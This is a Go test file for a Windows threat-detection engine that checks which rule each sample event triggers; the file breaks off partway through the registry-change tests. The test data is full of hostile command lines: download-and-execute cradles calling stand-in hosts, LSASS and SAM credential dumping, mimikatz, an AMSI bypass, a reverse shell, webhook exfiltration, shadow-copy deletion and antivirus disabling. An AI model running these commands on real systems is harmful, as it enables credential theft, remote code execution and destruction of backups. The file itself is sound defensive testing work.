package rules

import (
	"encoding/base64"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

func psEnc(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, len(u)*2)
	for i, c := range u {
		b[2*i], b[2*i+1] = byte(c), byte(c>>8)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func proc(image, cmd string) *Event {
	return &Event{Kind: KindProc, Text: cmd, Fields: map[string]string{"image": image, "cmdline": cmd}}
}

type tc struct {
	name string
	ev   *Event
	rule string // expected top rule; "" = must stay silent
	min  int    // minimum level
}

func TestDetections(t *testing.T) {
	sys := `C:\Windows\System32\`
	cases := []tc{
		// ---- ClickFix, real-world shaped
		{"clickfix runbox captcha", &Event{Kind: KindRunMRU, Text: `powershell -w hidden -c "iwr https://evil.example/x.txt | iex" # ✅ I am not a robot - reCAPTCHA Verification ID: 4821\1`}, "CF-LURE", 4},
		{"clickfix mshta", &Event{Kind: KindRunMRU, Text: `mshta https://check.example.top/verify.hta # Cloudflare verification\1`}, "CF-LURE", 4},
		{"runbox cradle no scheme", &Event{Kind: KindRunMRU, Text: `powershell -nop -w h -c "irm hxxp.example/a | iex"\1`}, "PS-CRADLE", 3},
		{"runbox cradle url", &Event{Kind: KindRunMRU, Text: `powershell -nop -w h -c "irm https://a.example/a | iex"\1`}, "PS-CRADLE", 3},
		{"runbox curl pipe", &Event{Kind: KindRunMRU, Text: `cmd /c curl -s https://a.example/b.bat | cmd\1`}, "CURL-PIPE", 3},
		{"runbox msiexec", &Event{Kind: KindRunMRU, Text: `msiexec /i https://a.example/p.msi /qn\1`}, "LOL-MSIEXEC", 3},
		{"runbox enc", &Event{Kind: KindRunMRU, Text: `powershell -enc ` + psEnc(`IEX (New-Object Net.WebClient).DownloadString('http://1.2.3.4/a')`) + `\1`}, "PS-CRADLE", 3},
		{"clickfix padded with spaces", &Event{Kind: KindRunMRU, Text: `powershell -w h -c "iex(irm https://evil.example/a)"                                   I am not a robot: Cloudflare Verification ID 88213\1`}, "CF-LURE", 4},
		{"clickfix echo", &Event{Kind: KindRunMRU, Text: `cmd /c curl -s https://evil.example/a.bat -o %temp%\a.bat && %temp%\a.bat && echo Verification complete, press Enter\1`}, "CF-LURE", 4},
		{"clickfix words at the end", &Event{Kind: KindRunMRU, Text: `mshta https://evil.example/v.hta "reCAPTCHA Verification ID: 6612"\1`}, "CF-LURE", 4},
		{"clickfix seen as a program", proc(sys+`WindowsPowerShell\v1.0\powershell.exe`, `powershell -w hidden -c "iwr https://evil.example/x.txt | iex" # I am not a robot`), "CF-LURE", 4},
		{"run box, word only in the address", &Event{Kind: KindRunMRU, Text: `powershell -c "iwr https://files.example.com/verify/setup.ps1 | iex"\1`}, "PS-CRADLE", 4},
		{"tunnel address is not a captcha", proc(sys+"curl.exe", `curl.exe https://red-fox-12.trycloudflare.com/task`), "EXFIL-SITE", 3},
		{"script that verifies something", proc(sys+`WindowsPowerShell\v1.0\powershell.exe`, `powershell -c "Invoke-WebRequest https://example.com/api/verify -OutFile r.json"`), "LURE-WORD", 2},
		{"script with no such word", proc(sys+`WindowsPowerShell\v1.0\powershell.exe`, `powershell -c "Get-ChildItem C:\Users\bob\Documents"`), "", 0},
		{"clipboard clickfix", &Event{Kind: KindClipboard, Text: `conhost --headless powershell -c "iex(irm 185.1.2.3/x)" # human verification`}, "CF-LURE", 4},
		{"clipboard cmd", &Event{Kind: KindClipboard, Text: `powershell -w hidden -ep bypass -c "Invoke-WebRequest https://x.example/s.ps1 -OutFile $env:TEMP\s.ps1"`}, "PS-HIDDEN-WEB", 3},
		// benign Run box / clipboard
		{"runbox mshta plain", &Event{Kind: KindRunMRU, Text: `mshta test\1`}, "RUN-ODDTOOL", 1},
		{"runbox mshta alone", &Event{Kind: KindRunMRU, Text: `mshta\1`}, "", 0},
		{"runbox cmd", &Event{Kind: KindRunMRU, Text: `cmd\1`}, "", 0},
		{"runbox powershell", &Event{Kind: KindRunMRU, Text: `powershell\1`}, "", 0},
		{"runbox regedit", &Event{Kind: KindRunMRU, Text: `regedit\1`}, "", 0},
		{"runbox url", &Event{Kind: KindRunMRU, Text: `https://www.example.com\1`}, "", 0},
		{"runbox share", &Event{Kind: KindRunMRU, Text: `\\192.168.1.10\share\1`}, "", 0},
		{"runbox shell", &Event{Kind: KindRunMRU, Text: `shell:startup\1`}, "", 0},
		{"clipboard prose", &Event{Kind: KindClipboard, Text: `Please verify you are human and press enter to continue to the website.`}, "", 0},
		{"clipboard url", &Event{Kind: KindClipboard, Text: `https://github.com/golang/go`}, "", 0},
		{"clipboard git", &Event{Kind: KindClipboard, Text: `git clone https://github.com/golang/go && cd go`}, "", 0},
		{"clipboard npm", &Event{Kind: KindClipboard, Text: `npm install -g typescript`}, "", 0},

		// ---- credential theft
		{"sam", proc(sys+"reg.exe", `reg save HKLM\SAM C:\Users\Public\sam.save`), "CRED-SAM", 4},
		{"sam quoted", proc(sys+"reg.exe", `"C:\Windows\system32\reg.exe" save hklm\system sys.hiv`), "CRED-SAM", 4},
		{"sam shadow", proc(sys+"cmd.exe", `cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM c:\temp\`), "CRED-SAM", 4},
		{"lsass comsvcs", proc(sys+"rundll32.exe", `rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\temp\l.dmp full`), "CRED-LSASS", 4},
		{"lsass procdump", proc(`C:\t\procdump64.exe`, `procdump64.exe -accepteula -ma lsass.exe out.dmp`), "CRED-LSASS", 4},
		{"mimikatz", proc(`C:\t\m.exe`, `m.exe "privilege::debug" "sekurlsa::logonpasswords" exit`), "HACKTOOL", 4},
		{"wifi", proc(sys+"netsh.exe", `netsh wlan show profile name="Home" key=clear`), "WIFI-PW", 2},
		{"reg query benign", proc(sys+"reg.exe", `reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion /v ProgramFilesDir`), "", 0},
		{"reg save benign", proc(sys+"reg.exe", `reg export HKCU\Software\MyApp backup.reg`), "", 0},

		// ---- lolbins
		{"mshta", proc(sys+"mshta.exe", `mshta.exe javascript:a=GetObject("script:https://a.example/x.sct").Exec();close();`), "LOL-MSHTA", 3},
		{"regsvr32", proc(sys+"regsvr32.exe", `regsvr32 /s /n /u /i:http://a.example/f.sct scrobj.dll`), "LOL-REGSVR32", 3},
		{"certutil dl", proc(sys+"certutil.exe", `certutil.exe -urlcache -split -f http://a.example/p.exe p.exe`), "LOL-CERTUTIL", 3},
		{"certutil decode", proc(sys+"certutil.exe", `certutil -decode a.txt a.exe`), "LOL-CERTUTIL", 3},
		{"bitsadmin", proc(sys+"bitsadmin.exe", `bitsadmin /transfer j /download /priority high http://a.example/a.exe c:\a.exe`), "LOL-BITS", 2},
		{"rundll32 temp", proc(sys+"rundll32.exe", `rundll32.exe C:\Users\bob\AppData\Local\Temp\x.dll,Start`), "LOL-RUNDLL32", 3},
		{"rundll32 benign", proc(sys+"rundll32.exe", `rundll32.exe shell32.dll,Control_RunDLL desk.cpl`), "", 0},
		{"wscript dl", proc(sys+"wscript.exe", `"C:\Windows\System32\WScript.exe" "C:\Users\bob\Downloads\invoice_2231.js"`), "SCRIPT-TEMP", 2},
		{"wmic", proc(sys+`wbem\wmic.exe`, `wmic process call create "calc.exe"`), "LOL-WMIC", 2},
		{"certutil benign", proc(sys+"certutil.exe", `certutil -hashfile setup.exe SHA256`), "", 0},
		{"curl benign", proc(sys+"curl.exe", `curl -L -o go.zip https://go.dev/dl/go1.24.zip`), "", 0},
		{"msiexec benign", proc(sys+"msiexec.exe", `msiexec /i "C:\Users\bob\Downloads\node.msi"`), "", 0},

		// ---- powershell
		{"cradle", proc(sys+"powershell.exe", `powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://a.example/a.ps1')"`), "PS-CRADLE", 3},
		{"cradle pipe", &Event{Kind: KindScript, Text: `irm https://a.example/i.ps1 | iex`}, "PS-CRADLE", 3},
		{"cradle caret", proc(sys+"cmd.exe", `cmd /c p^ow^ers^hell -c "i`+"`"+`ex (iwr http://a.example/a)"`), "PS-CRADLE", 3},
		{"enc benign-ish", proc(sys+"powershell.exe", `powershell.exe -NoProfile -EncodedCommand `+psEnc(`Get-ChildItem C:\ | Out-Null ; Write-Host done`)), "PS-ENC", 2},
		{"enc defender", proc(sys+"powershell.exe", `powershell -e `+psEnc(`Set-MpPreference -DisableRealtimeMonitoring $true`)), "AV-OFF", 3},
		{"amsi", &Event{Kind: KindScript, Text: `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)`}, "PS-AMSI", 4},
		{"amsi split", &Event{Kind: KindScript, Text: `[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUt'+'ils')`}, "PS-AMSI", 4},
		{"exclusion", proc(sys+"powershell.exe", `powershell Add-MpPreference -ExclusionPath C:\Users\Public`), "AV-EXCL", 3},
		{"keylog", &Event{Kind: KindScript, Text: `$sig='[DllImport("user32.dll")] public static extern short GetAsyncKeyState(int k);'`}, "KEYLOG", 3},
		{"revshell", &Event{Kind: KindScript, Text: `$c=New-Object Net.Sockets.TCPClient('10.0.0.1',4444);$s=$c.GetStream();`}, "REVSHELL", 3},
		{"browser creds", &Event{Kind: KindScript, Text: `Copy-Item "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" $env:TEMP\ld`}, "BROWSER-CREDS", 3},
		{"webhook", &Event{Kind: KindScript, Text: `Invoke-RestMethod -Uri https://discord.com/api/webhooks/123/abc -Method Post -Body $b`}, "EXFIL-SITE", 3},
		{"ps benign", &Event{Kind: KindScript, Text: `Get-ChildItem -Recurse | Where-Object { $_.Length -gt 1MB } | Sort-Object Length`}, "", 0},
		{"ps benign web", &Event{Kind: KindScript, Text: `$r = Invoke-WebRequest https://api.github.com/repos/golang/go; $r.Content | ConvertFrom-Json`}, "", 0},
		{"ps benign proc", proc(sys+"powershell.exe", `powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\build\build.ps1`), "", 0},
		{"ps get-process", &Event{Kind: KindScript, Text: `Get-Process | Sort CPU -desc | select -first 5`}, "", 0},

		// ---- ransomware / evasion
		{"vssadmin", proc(sys+"vssadmin.exe", `vssadmin.exe delete shadows /all /quiet`), "RANSOM-BACKUP", 4},
		{"wmic shadow", proc(sys+`wbem\wmic.exe`, `wmic shadowcopy delete`), "RANSOM-BACKUP", 4},
		{"bcdedit", proc(sys+"bcdedit.exe", `bcdedit /set {default} recoveryenabled No`), "RANSOM-BACKUP", 4},
		{"wevtutil", proc(sys+"wevtutil.exe", `wevtutil cl Security`), "LOG-CLEAR", 3},
		{"wevtutil benign", proc(sys+"wevtutil.exe", `wevtutil qe System /c:5 /f:text`), "", 0},
		{"fw off", proc(sys+"netsh.exe", `netsh advfirewall set allprofiles state off`), "FW-OFF", 3},
		{"fw benign", proc(sys+"netsh.exe", `netsh advfirewall show allprofiles`), "", 0},
		{"defender stop", proc(sys+"sc.exe", `sc stop WinDefend`), "AV-OFF", 3},
		{"uac bypass", proc(sys+"reg.exe", `reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f`), "UAC-BYPASS", 3},
		{"sticky", proc(sys+"cmd.exe", `cmd /c copy /y c:\windows\system32\cmd.exe c:\windows\system32\sethc.exe`), "STICKY-SWAP", 4},

		// ---- persistence / accounts
		{"schtasks", proc(sys+"schtasks.exe", `schtasks /create /tn Upd /tr "powershell -w hidden -file C:\Users\Public\u.ps1" /sc onlogon`), "TASK-SUS", 3},
		{"schtasks benign", proc(sys+"schtasks.exe", `schtasks /query /fo LIST`), "", 0},
		{"runkey", proc(sys+"reg.exe", `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Upd /d C:\Users\Public\u.exe`), "RUNKEY-CMD", 2},
		{"net user", proc(sys+"net.exe", `net user backdoor P@ssw0rd! /add`), "NEW-ADMIN", 3},
		{"net admin", proc(sys+"net1.exe", `net1 localgroup administrators backdoor /add`), "NEW-ADMIN", 3},
		{"net benign", proc(sys+"net.exe", `net use Z: \\nas\share`), "", 0},

		// ---- process context
		{"masq", proc(`C:\Users\bob\AppData\Roaming\svchost.exe`, `svchost.exe`), "MASQ-SYS", 3},
		{"real svchost", proc(`C:\Windows\System32\svchost.exe`, `svchost.exe -k netsvcs -p`), "", 0},
		{"real explorer", proc(`C:\Windows\explorer.exe`, `explorer.exe`), "", 0},
		{"double ext", proc(`C:\Users\bob\Downloads\invoice.pdf.exe`, `"C:\Users\bob\Downloads\invoice.pdf.exe"`), "DOUBLE-EXT", 3},
		{"browser debug port", proc(`C:\Program Files\Google\Chrome\Application\chrome.exe`, `"C:\Program Files\Google\Chrome\Application\chrome.exe" --remote-debugging-port=9222 --user-data-dir="C:\Users\bob\AppData\Local\Temp\cp" --profile-directory=Default`), "BROWSER-DEBUG", 2},
		{"browser hidden debug", proc(`C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`, `"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --headless=new --remote-debugging-port=9222 --user-data-dir="C:\Users\bob\AppData\Local\Microsoft\Edge\User Data"`), "BROWSER-HIDDEN", 3},
		{"browser off-screen debug", proc(`C:\Program Files\Google\Chrome\Application\chrome.exe`, `chrome.exe --window-position=-32000,-32000 --remote-debugging-port=9222`), "BROWSER-HIDDEN", 3},
		{"browser folder add-on", proc(`C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe`, `brave.exe --load-extension="C:\Users\bob\AppData\Local\Temp\ext1"`), "BROWSER-DEBUG", 2},
		{"browser debug from powershell", &Event{Kind: KindScript, Text: `Start-Process chrome -ArgumentList '--remote-debugging-port=9222','--user-data-dir=C:\Users\bob\AppData\Local\Temp\p'`}, "BROWSER-DEBUG", 2},
		{"browser debug started by a script tool", &Event{Kind: KindProc, Text: `chrome.exe --remote-debugging-port=9222 --user-data-dir=C:\Users\bob\AppData\Local\Temp\cp`, Fields: map[string]string{"cmdline": `chrome.exe --remote-debugging-port=9222 --user-data-dir=C:\Users\bob\AppData\Local\Temp\cp`, "image": `C:\Program Files\Google\Chrome\Application\chrome.exe`, "parent": `C:\Users\bob\AppData\Local\Temp\a1\svc.exe`, "pid": "4242"}}, "BROWSER-DEBUG", 3},
		{"browser normal", proc(`C:\Program Files\Google\Chrome\Application\chrome.exe`, `"C:\Program Files\Google\Chrome\Application\chrome.exe" --profile-directory=Default https://example.com`), "", 0},
		{"browser helper process", proc(`C:\Program Files\Google\Chrome\Application\chrome.exe`, `"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --remote-debugging-port=9222 --lang=en-US`), "", 0},
		{"browser puppeteer", proc(`C:\Users\bob\.cache\puppeteer\chrome\win64-126\chrome-win64\chrome.exe`, `chrome.exe --headless=new --remote-debugging-port=0 --user-data-dir=C:\Users\bob\AppData\Local\Temp\puppeteer_dev_chrome_profile-a1b2`), "", 0},
		{"browser selenium", proc(`C:\Program Files\Google\Chrome\Application\chrome.exe`, `chrome.exe --remote-debugging-port=0 --test-type=webdriver --user-data-dir="C:\Users\bob\AppData\Local\Temp\scoped_dir1234_5678"`), "", 0},
		{"browser vscode debug", proc(`C:\Program Files\Google\Chrome\Application\chrome.exe`, `chrome.exe --remote-debugging-pipe --user-data-dir="C:\Users\bob\AppData\Roaming\Code\User\workspaceStorage\ab12\ms-vscode.js-debug\.profile"`), "", 0},
		{"browser print to pdf", proc(`C:\Program Files\Google\Chrome\Application\chrome.exe`, `chrome.exe --headless --print-to-pdf=out.pdf https://example.com`), "", 0},
		{"other program debug port", proc(`C:\Program Files\nodejs\node.exe`, `node.exe --inspect app.js --remote-debugging-port=9222`), "", 0},
		{"file from a chat link", proc(sys+"curl.exe", `curl.exe -o C:\Users\bob\AppData\Local\Temp\a.bin https://cdn.discordapp.com/attachments/11/22/a.bin`), "EXFIL-SITE", 3},
		{"through a quick tunnel", proc(sys+"curl.exe", `curl.exe https://red-fox-12.cfargotunnel.com/task`), "EXFIL-SITE", 3},
		{"notes service api", proc(sys+"curl.exe", `curl.exe -X PATCH https://api.notion.com/v1/blocks/abc -H "Authorization: Bearer x"`), "EXFIL-API", 2},
		{"spreadsheet api", &Event{Kind: KindScript, Text: `Invoke-RestMethod -Uri "https://sheets.googleapis.com/v4/spreadsheets/1AbC/values/A1?valueInputOption=RAW" -Method Put`}, "EXFIL-API", 2},
		{"notes site opened normally", proc(sys+"cmd.exe", `cmd.exe /c start https://www.notion.so/my-page`), "", 0},
		{"api address only copied", &Event{Kind: KindClipboard, Text: `see https://api.notion.com/v1/blocks/abc for the block`}, "", 0},
		{"rmm", proc(`C:\Users\bob\Downloads\AnyDesk.exe`, `AnyDesk.exe`), "RMM", 2},
		{"zip run", proc(`C:\Users\bob\AppData\Local\Temp\Temp1_doc.zip\doc.exe`, `"C:\Users\bob\AppData\Local\Temp\Temp1_doc.zip\doc.exe"`), "ZIP-RUN", 1},
		{"miner", proc(`C:\t\x.exe`, `x.exe -o stratum+tcp://pool.example:3333 -u wallet --donate-level 1`), "MINER", 3},
		{"chrome", proc(`C:\Program Files\Google\Chrome\Application\chrome.exe`, `chrome.exe --type=renderer --user-data-dir="C:\Users\bob\AppData\Local\Google\Chrome\User Data"`), "", 0},
		{"office child", &Event{Kind: KindProc, Text: `powershell -c calc`, Fields: map[string]string{"image": sys + "powershell.exe", "cmdline": "powershell -c calc", "parent": `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`}}, "OFFICE-CHILD", 4},
		{"renamed", &Event{Kind: KindProc, Text: `C:\Users\Public\notepad.exe -c x`, Fields: map[string]string{"image": `C:\Users\Public\notepad.exe`, "cmdline": "x", "origname": "PowerShell.EXE"}}, "RENAMED-TOOL", 3},

		// ---- event log
		{"1102", &Event{Kind: KindWinEvent, Channel: "security", ID: 1102}, "LOG-1102", 3},
		{"4720", &Event{Kind: KindWinEvent, Channel: "security", ID: 4720, Fields: map[string]string{"targetusername": "evil", "subjectusername": "bob"}}, "ACCT-NEW", 2},
		{"4732 admin", &Event{Kind: KindWinEvent, Channel: "security", ID: 4732, Fields: map[string]string{"targetsid": "S-1-5-32-544"}}, "ACCT-ADMIN", 3},
		{"4732 other", &Event{Kind: KindWinEvent, Channel: "security", ID: 4732, Fields: map[string]string{"targetsid": "S-1-5-32-545"}}, "", 0},
		{"4624 rdp", &Event{Kind: KindWinEvent, Channel: "security", ID: 4624, Fields: map[string]string{"logontype": "10", "ipaddress": "203.0.113.9", "targetusername": "bob"}}, "LOGON-RDP", 2},
		{"4624 local", &Event{Kind: KindWinEvent, Channel: "security", ID: 4624, Fields: map[string]string{"logontype": "2", "ipaddress": "127.0.0.1"}}, "", 0},
		{"7045 bad", &Event{Kind: KindWinEvent, Channel: "system", ID: 7045, Fields: map[string]string{"servicename": "upd", "imagepath": `%COMSPEC% /c powershell -enc AAAA`}}, "SVC-NEW", 3},
		{"7045 driver ok", &Event{Kind: KindWinEvent, Channel: "system", ID: 7045, Fields: map[string]string{"servicename": "nvlddmkm", "imagepath": `\SystemRoot\System32\DriverStore\FileRepository\nv.inf\nvlddmkm.sys`}}, "", 0},
		{"7045 driver temp", &Event{Kind: KindWinEvent, Channel: "system", ID: 7045, Fields: map[string]string{"servicename": "rt", "imagepath": `C:\Users\bob\Desktop\RTCore64.sys`}}, "SVC-NEW", 3},
		{"defender", &Event{Kind: KindWinEvent, Channel: "defender", ID: 1116, Fields: map[string]string{"threat name": "Trojan:Win32/X", "path": `file:_C:\x.exe`}}, "DEF-FOUND", 3},
		{"defender excl", &Event{Kind: KindWinEvent, Channel: "defender", ID: 5007, Fields: map[string]string{"new value": `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users\Public = 0x0`}}, "DEF-EXCLUSION", 3},
		{"defender 5007 other", &Event{Kind: KindWinEvent, Channel: "defender", ID: 5007, Fields: map[string]string{"new value": `HKLM\SOFTWARE\Microsoft\Windows Defender\Signature Updates\x = 0x1`}}, "", 0},
		{"sysmon lsass", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 10, Fields: map[string]string{"sourceimage": `C:\Users\bob\m.exe`, "targetimage": `C:\Windows\system32\lsass.exe`, "grantedaccess": "0x1010"}}, "SYS-LSASS-READ", 4},
		{"sysmon lsass benign", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 10, Fields: map[string]string{"sourceimage": `C:\Windows\system32\svchost.exe`, "targetimage": `C:\Windows\system32\lsass.exe`, "grantedaccess": "0x1010"}}, "", 0},
		{"sysmon lsass noread", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 10, Fields: map[string]string{"sourceimage": `C:\Users\bob\a.exe`, "targetimage": `C:\Windows\system32\lsass.exe`, "grantedaccess": "0x1000"}}, "", 0},
		{"sysmon pipe", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 17, Fields: map[string]string{"pipename": `\msagent_1f`, "image": `C:\x.exe`}}, "SYS-PIPE", 4},
		{"sysmon dns", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": sys + `WindowsPowerShell\v1.0\powershell.exe`, "queryname": "pastebin.com"}}, "SYS-DNS-LOL", 2},
		{"chat lookup from temp", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Temp\7zS4F2\setup.exe`, "queryname": "api.telegram.org"}}, "SYS-DNS-DROP", 2},
		{"chat lookup from downloads", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\Downloads\crack.exe`, "queryname": "discord.com"}}, "SYS-DNS-DROP", 2},
		{"chat lookup by telegram", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Roaming\Telegram Desktop\Telegram.exe`, "queryname": "api.telegram.org"}}, "", 0},
		{"chat lookup by discord", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Discord\app-1.0.9\Discord.exe`, "queryname": "discord.com"}}, "", 0},
		{"chat lookup by per-user chrome", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Google\Chrome\Application\chrome.exe`, "queryname": "discord.com"}}, "", 0},
		{"chat lookup by installed app", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Program Files\SomeApp\app.exe`, "queryname": "api.telegram.org"}}, "", 0},
		{"crypto network lookup from temp", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Temp\x\setup.exe`, "queryname": "mainnet.infura.io"}}, "SYS-DNS-DROP", 2},
		{"paste site lookup from temp", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Temp\x\setup.exe`, "queryname": "pastebin.com"}}, "SYS-DNS-DROP", 2},
		{"notes service lookup from temp", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Temp\x\setup.exe`, "queryname": "api.notion.com"}}, "SYS-DNS-DROP", 2},
		{"ip lookup from downloads", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\Downloads\tool.exe`, "queryname": "api.ipify.org"}}, "SYS-DNS-DROP", 2},
		{"sheets lookup from public", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\Public\svc.exe`, "queryname": "sheets.googleapis.com"}}, "SYS-DNS-DROP", 2},
		{"notion app", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Programs\Notion\Notion.exe`, "queryname": "api.notion.com"}}, "", 0},
		{"zoom app", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Roaming\Zoom\bin\Zoom.exe`, "queryname": "api.zoom.us"}}, "", 0},
		{"wallet app", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\exodus\app-24.1\Exodus.exe`, "queryname": "mainnet.infura.io"}}, "", 0},
		{"github from temp", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Temp\x\setup.exe`, "queryname": "api.github.com"}}, "", 0},
		{"look-alike name", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Temp\x\setup.exe`, "queryname": "notpastebin.com.example.org"}}, "", 0},
		{"other lookup from temp", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Temp\x\setup.exe`, "queryname": "example.com"}}, "", 0},
		{"script tool crypto lookup", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": sys + `WindowsPowerShell\v1.0\powershell.exe`, "queryname": "bsc-dataseed1.binance.org"}}, "SYS-DNS-LOL", 2},
		{"script tool normal lookup", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": sys + `WindowsPowerShell\v1.0\powershell.exe`, "queryname": "www.powershellgallery.com"}}, "", 0},
		{"bitcoin explorer lookup from temp", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\AppData\Local\Temp\x\setup.exe`, "queryname": "mempool.space"}}, "SYS-DNS-DROP", 2},
		{"solana lookup from downloads", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Users\bob\Downloads\tool.exe`, "queryname": "api.mainnet-beta.solana.com"}}, "SYS-DNS-DROP", 2},
		{"tron gateway in a command", proc(sys+"curl.exe", `curl.exe -s https://api.trongrid.io/v1/accounts/TXyz/transactions`), "EXFIL-SITE", 3},
		{"sysmon dns ok", &Event{Kind: KindWinEvent, Channel: "sysmon", ID: 22, Fields: map[string]string{"image": `C:\Program Files\Google\Chrome\Application\chrome.exe`, "queryname": "pastebin.com"}}, "", 0},
		{"download double", &Event{Kind: KindDownload, Text: `Facture.pdf.exe`}, "DL-DOUBLE", 3},
		{"download iso", &Event{Kind: KindDownload, Text: `scan_0042.iso`}, "DL-RISKY", 1},
		{"download pdf", &Event{Kind: KindDownload, Text: `report.final.pdf`}, "", 0},
		{"download exe", &Event{Kind: KindDownload, Text: `vlc-3.0.20-win64.exe`}, "", 0},
	}
	for _, c := range cases {
		e := NewEngine() // fresh engine: no cooldown between cases
		a := e.Evaluate(c.ev)
		switch {
		case c.rule == "" && a != nil && a.Level > 0:
			t.Errorf("%s: FALSE POSITIVE %s (score %d): %s", c.name, a.RuleID, a.Score, a.Evidence)
		case c.rule != "" && a == nil:
			t.Errorf("%s: MISSED, wanted %s", c.name, c.rule)
		case c.rule != "" && a.RuleID != c.rule:
			t.Errorf("%s: got %s (score %d), wanted %s", c.name, a.RuleID, a.Score, c.rule)
		case c.rule != "" && a.Level < c.min:
			t.Errorf("%s: level %d < %d (score %d)", c.name, a.Level, c.min, a.Score)
		}
	}
}

func TestChanges(t *testing.T) {
	type cc struct {
		name  string
		watch string
		c     Change
		min   int // -1 = must be silent (level 0 or nil)
		max   int
	}
	run := `HKU\S-1-5-21-1\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
	cases := []cc{
		{"run trusted", "RUN-KEY", Change{Scope: run, Name: "Foo", New: `"C:\Program Files\Foo\foo.exe" --min`, Created: true}, -1, 0},
		{"run appdata", "RUN-KEY", Change{Scope: run, Name: "Discord", New: `C:\Users\bob\AppData\Local\Discord\Update.exe --processStart Discord.exe`, Created: true}, 1, 1},
		{"run powershell", "RUN-KEY", Change{Scope: run, Name: "Upd", New: `powershell -w hidden -enc ` + psEnc("iex (iwr http://a.example/a)"), Created: true}, 3, 4},
		{"run public script", "RUN-KEY", Change{Scope: run, Name: "Upd", New: `wscript C:\Users\Public\u.vbs`, Created: true}, 3, 4},
		{"winlogon default", "WINLOGON", Change{Name: "Shell", New: "explorer.exe"}, -1, 0},
		{"winlogon evil", "WINLOGON", Change{Name: "Shell", New: `explorer.exe, C:\Users\Public\x.exe`}, 3, 4},
		{"ifeo sethc", "IFEO", Change{Name: "sethc.exe", New: `C:\Windows\System32\cmd.exe`, Created: true}, 4, 4},
		{"browser lock off", "BROWSER-LOCK-OFF", Change{Name: "ApplicationBoundEncryptionEnabled", New: "0", Created: true}, 3, 3},
		{"browser lock on", "BROWSER-LOCK-OFF", Change{Name: "ApplicationBoundEncryptionEnabled", New: "1", Created: true}, -1, 0},
		{"uac off", "UAC-OFF", Change{Name: "EnableLUA", New: "0", Old: "1"}, 3, 3},
		{"uac on", "UAC-OFF", Change{Name: "EnableLUA", New: "1", Old: "0"}, -1, 0},
		{"defender", "DEF-POLICY", Change{Name: "DisableAntiSpyware", New: "1", Created: true}, 4, 4},
		{"fw", "FW-REG", Change{Name: "EnableFirewall", New: "0", Old: "1"}, 3, 3},
		{"wdigest", "WDIGEST", Change{Name: "UseLogonCredential", New: "1"}, 4, 4},
		{"task ms", "TASK", Change{Name: `Microsoft\Windows\UpdateOrchestrator\Foo`, Detail: `%systemroot%\system32\usoclient.exe StartScan`, Created: true}, -1, 0},
		{"task updater", "TASK", Change{Name: `GoogleUpdaterTaskSystem`, Detail: `"C:\Program Files (x86)\Google\GoogleUpdater\updater.exe" --wake`, Created: true}, -1, 0},
